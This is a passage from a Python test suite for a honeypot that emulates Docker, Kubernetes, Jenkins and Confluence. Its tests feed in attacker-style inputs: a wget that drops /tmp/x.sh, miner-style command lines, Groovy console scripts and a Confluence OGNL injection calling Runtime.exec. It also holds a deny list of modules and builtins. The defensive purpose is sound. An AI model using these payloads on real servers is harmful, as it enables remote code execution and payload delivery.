        self.assertIn(f"Linux {host} ", text)                       # the container's name, not the host's
        self.assertRegex(text, r"(?m)^\d+$")                        # the processor count of the pipe
        row = rec["detail"]["shell"][0]
        self.assertEqual(sorted(row), ["cmd", "fetch", "honey", "intents", "out", "persist"])
        self.assertIn("uid=0(root)", row["out"])
        self.assertIn("download", row["intents"])
        self.assertEqual(row["fetch"][0]["file"], "/tmp/x.sh")
        self.assertNotIn("http://", json.dumps(rec["detail"]))      # every address is stored defanged
        json.dumps(rec["detail"])                                   # the detail is written as JSON

    def test_a_file_written_in_one_exec_is_there_in_the_next_and_only_in_that_container(self):
        docker_exec("orders-api", "echo stage97 > /tmp/mark; hostname")
        _, text, _ = docker_exec("orders-api", "cat /tmp/mark; hostname")
        host = cloudpot._docker_baked_id("orders-api")[:12]
        self.assertEqual(text, f"stage97\n{host}\n")
        _, text, _ = docker_exec("nginx-proxy", "cat /tmp/mark")
        self.assertIn("No such file", text)                         # another container is another room
        _, text, _ = docker_exec("orders-api", "cat /tmp/mark", peer=OTHER)
        self.assertIn("No such file", text)                         # and so is another visitor

    def test_a_container_has_no_systemd(self):
        _, text, _ = docker_exec("orders-api", "systemctl status docker")
        self.assertIn("not been booted with systemd", text)

    def test_a_created_container_prints_its_script_and_the_script_is_an_artifact(self):
        script = "#!/bin/sh\n" + "cd /tmp; wg" + "et " + DROP + " -O x.sh; id; hostname"
        call("docker", "POST", "/images/create?fromImage=alpine")
        _, _, doc, rec = jcall("docker", "POST", "/containers/create", {"Image": "alpine", "Entrypoint": ["sh", "-c", script]})
        cid = doc["Id"]
        meta = rec["detail"]["artifacts"]
        self.assertEqual(len(meta), 1)
        self.assertNotIn("data", meta[0])
        self.assertEqual(meta[0]["sha256"], hashlib.sha256(script.encode()).hexdigest())
        self.assertEqual((meta[0]["size"], meta[0]["kind"], meta[0]["arch"]), (len(script), "script", None))
        self.assertEqual(meta[0]["how"], "docker containers/create")
        self.assertEqual(rec["artifacts"][0]["data"], script.encode())       # the bytes ride on the record itself
        json.dumps(rec["detail"])
        status, _, _, rec = call("docker", "POST", f"/containers/{cid}/start")
        self.assertEqual(status, 204)
        self.assertIn("uid=0(root)", rec["detail"]["shell"][0]["out"])
        _, _, body, rec = call("docker", "GET", f"/containers/{cid}/logs?stdout=1")
        text = unstream(body).decode()
        self.assertIn("uid=0(root)", text)
        self.assertTrue(text.endswith(cid[:12] + "\n"))
        self.assertNotIn("shell", rec["detail"])                    # the log is what start printed, not a second run

    def test_a_script_that_carries_a_planted_secret_is_kept_without_it(self):
        call("docker", "POST", "/images/create?fromImage=alpine")
        _, _, _, rec = jcall("docker", "POST", "/containers/create",
                             {"Image": "alpine", "Cmd": ["sh", "-c", f"export K={cloudpot.ENV_AWS_SECRET}; id"]})
        self.assertNotIn(cloudpot.ENV_AWS_SECRET, json.dumps(rec, default=str))
        self.assertTrue(rec["artifacts"][0]["scrubbed"])

    def test_the_canned_table_still_answers_when_the_pretend_shell_fails(self):
        real = dbkit.run_shell
        dbkit.run_shell = lambda *a, **k: (_ for _ in ()).throw(RuntimeError("down"))
        try:
            _, text, rec = docker_exec("orders-api", "id; nosuch")
        finally:
            dbkit.run_shell = real
        self.assertEqual(text, "uid=0(root) gid=0(root) groups=0(root)\n")
        self.assertEqual(rec["detail"]["shell"][0]["cmd"], "id; nosuch")


class KubeShell(Fixed):
    def test_kubelet_run_answers_from_the_pretend_shell_as_the_pod(self):
        path = f"/run/default/{POD}/orders-api"
        status, _, out, rec = call("kubelet", "POST", path, None, ("cmd=" + quote(MINER_LINE)).encode())
        self.assertEqual(status, 200)
        self.assertIn(b"uid=0(root)", out)
        self.assertIn(f"Linux {POD} ".encode(), out)
        self.assertEqual(rec["exploit"], "Kubelet Run Command")
        self.assertEqual(rec["detail"]["shell"][0]["fetch"][0]["file"], "/tmp/x.sh")
        _, _, out, _ = call("kubelet", "POST", path, None, b"cmd=ls+/tmp/x.sh")
        self.assertIn(b"x.sh", out)                                 # the download of the first call is still there

    def test_exec_over_a_websocket_gets_the_output_frames(self):
        key = base64.b64encode(b"0123456789abcdef").decode()
        path = f"/api/v1/namespaces/default/pods/{POD}/exec?command=sh&command=-c&command=" + quote("id; hostname") + "&stdout=1"
        head = {"Upgrade": "websocket", "Connection": "Upgrade", "Sec-WebSocket-Key": key,
                "Sec-WebSocket-Protocol": "v4.channel.k8s.io"}
        status, hdrs, body, rec = call("kube", "GET", path, head)
        hdrs = dict(hdrs)
        self.assertEqual(status, 101)
        want = base64.b64encode(hashlib.sha1((key + "258EAFA5-E914-47DA-95CA-C5AB0DC85B11").encode()).digest()).decode()
        self.assertEqual((hdrs["Sec-WebSocket-Accept"], hdrs["Sec-WebSocket-Protocol"]), (want, "v4.channel.k8s.io"))
        self.assertEqual(body[0], 0x82)                             # one binary frame, channel 1 (stdout) first
        n = body[1]
        self.assertEqual(body[2:2 + n], b"\x01uid=0(root) gid=0(root) groups=0(root)\n" + POD.encode() + b"\n")
        self.assertIn(b'"status":"Success"', body)
        self.assertEqual(rec["exploit"], "Kubernetes Exec")
        self.assertEqual(rec["detail"]["shell"][0]["cmd"], "id; hostname")
        # without the WebSocket handshake the API still asks for an upgrade, and nothing is answered
        status, _, _, rec = call("kube", "GET", path)
        self.assertEqual((status, rec["exploit"]), (400, "Kubernetes Exec Attempt"))
        self.assertNotIn("shell", rec["detail"])


class JenkinsShell(Fixed):
    def run_script(self, script, peer=PEER):
        return call("jenkins", "POST", "/scriptText", None, ("script=" + quote(script)).encode(), peer)

    def test_the_console_runs_a_miner_style_line_in_the_pretend_shell(self):
        script = 'println(["sh", "-c", "' + MINER_LINE + '"].exec' + 'ute().text)'
        status, _, body, rec = self.run_script(script)
        self.assertEqual(status, 200)
        self.assertIn(b"uid=0(root) gid=0(root) groups=0(root)", body)
        self.assertIn(f"Linux {cloudpot.NODE} ".encode(), body)     # the build server, not a container
        row = rec["detail"]["shell"][0]
        self.assertEqual(row["cmd"].split(";")[0], "cd /tmp")
        self.assertEqual(row["fetch"][0]["file"], "/tmp/x.sh")
        self.assertIn("download", row["intents"])
        # the room is kept: the file of the first script is there for the second
        _, _, body, _ = self.run_script('println "ls -la /tmp/x.sh".exec' + 'ute().text')
        self.assertIn(b"x.sh", body)
        self.assertNotIn(b"No such file", body)
        _, _, body, _ = self.run_script('println "ls /tmp/x.sh".exec' + 'ute().text', peer=OTHER)
        self.assertIn(b"No such file", body)

    def test_the_groovy_script_is_an_artifact(self):
        script = 'def p = "id".exec' + 'ute()\nprintln p.text\n'
        _, _, _, rec = self.run_script(script)
        meta = rec["detail"]["artifacts"][0]
        self.assertEqual(meta["sha256"], hashlib.sha256(script.encode()).hexdigest())
        self.assertEqual((meta["size"], meta["kind"], meta["how"]), (len(script), "script", "jenkins script console"))
        self.assertNotIn("data", meta)
        self.assertEqual(rec["artifacts"][0]["data"], script.encode())
        json.dumps(rec["detail"])

    def test_a_bare_env_still_shows_the_planted_environment_and_stores_none_of_it(self):
        _, _, body, rec = self.run_script('println "env".exec' + 'ute().text')
        self.assertIn(cloudpot.ENV_AWS_SECRET.encode(), body)
        self.assertNotIn(cloudpot.ENV_AWS_SECRET, json.dumps(rec, default=str))
        self.assertTrue(rec["detail"]["shell"][0]["honey"])


class PortalShell(unittest.TestCase):
    def setUp(self):
        dbkit.forget_shells()

    def test_confluence_ognl_command_is_answered_by_the_pretend_shell(self):
        line = "id; uname -a; nproc"
        expr = ('/${(#a=@java.lang.Runtime@getRuntime().exec("' + line + '").getInputStream())'
                '.(@x@getResponse().setHeader("X-Cmd-Response",#a))}/')
        status, head, _, rec = portalpot.handle("confluence", "GET", quote(expr, safe="/"), {}, b"", PEER)
        said = dict(head)["X-Cmd-Response"]
        self.assertEqual(status, 302)
        self.assertIn("uid=0(root) gid=0(root) groups=0(root)", said)
        self.assertIn("Linux wiki01 ", said)
        row = rec["detail"]["shell"][0]
        self.assertEqual(row["cmd"], line)
        self.assertIn("recon", row["intents"])
        self.assertIn("uid=0(root)", row["out"])
        json.dumps(rec["detail"])


class NothingReachesOut(unittest.TestCase):
    BANNED = {"subprocess", "socket", "urllib.request", "http.client", "requests", "os", "ctypes", "multiprocessing"}

    def test_the_decoys_import_nothing_that_runs_or_connects(self):
        for name in ("cloudpot.py", "portalpot.py"):
            tree = ast.parse((ROOT / "uninvited" / name).read_text(encoding="utf-8"))
            seen = set()
            for node in ast.walk(tree):
                if isinstance(node, ast.Import):
                    seen |= {a.name for a in node.names}
                elif isinstance(node, ast.ImportFrom) and node.level == 0:
                    seen.add(node.module or "")
                    seen |= {f"{node.module}.{a.name}" for a in node.names}
            self.assertEqual(seen & self.BANNED, set(), name)
            calls = {n.func.id for n in ast.walk(tree) if isinstance(n, ast.Call) and isinstance(n.func, ast.Name)}
            self.assertEqual(calls & {"eval", "exec", "open", "__import__", "compile"}, set(), name)


if __name__ == "__main__":
    unittest.main()
